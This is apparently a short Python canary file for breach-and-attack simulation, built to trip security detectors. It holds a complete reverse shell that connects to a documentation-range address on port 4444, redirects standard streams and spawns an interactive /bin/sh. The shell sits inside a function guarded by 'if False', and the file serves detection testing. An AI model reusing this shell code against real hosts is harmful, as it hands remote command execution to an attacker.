# BAS-CANARY: neutered reverse shell signature. Target is RFC5737 TEST-NET.
import socket, subprocess, os
def _bas_never_call():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect(('192.0.2.123', 4444))  # TEST-NET-1, unreachable
    os.dup2(s.fileno(), 0); os.dup2(s.fileno(), 1); os.dup2(s.fileno(), 2)
    subprocess.call(['/bin/sh', '-i'])
if False:  # BAS canary guard — never executed
    _bas_never_call()
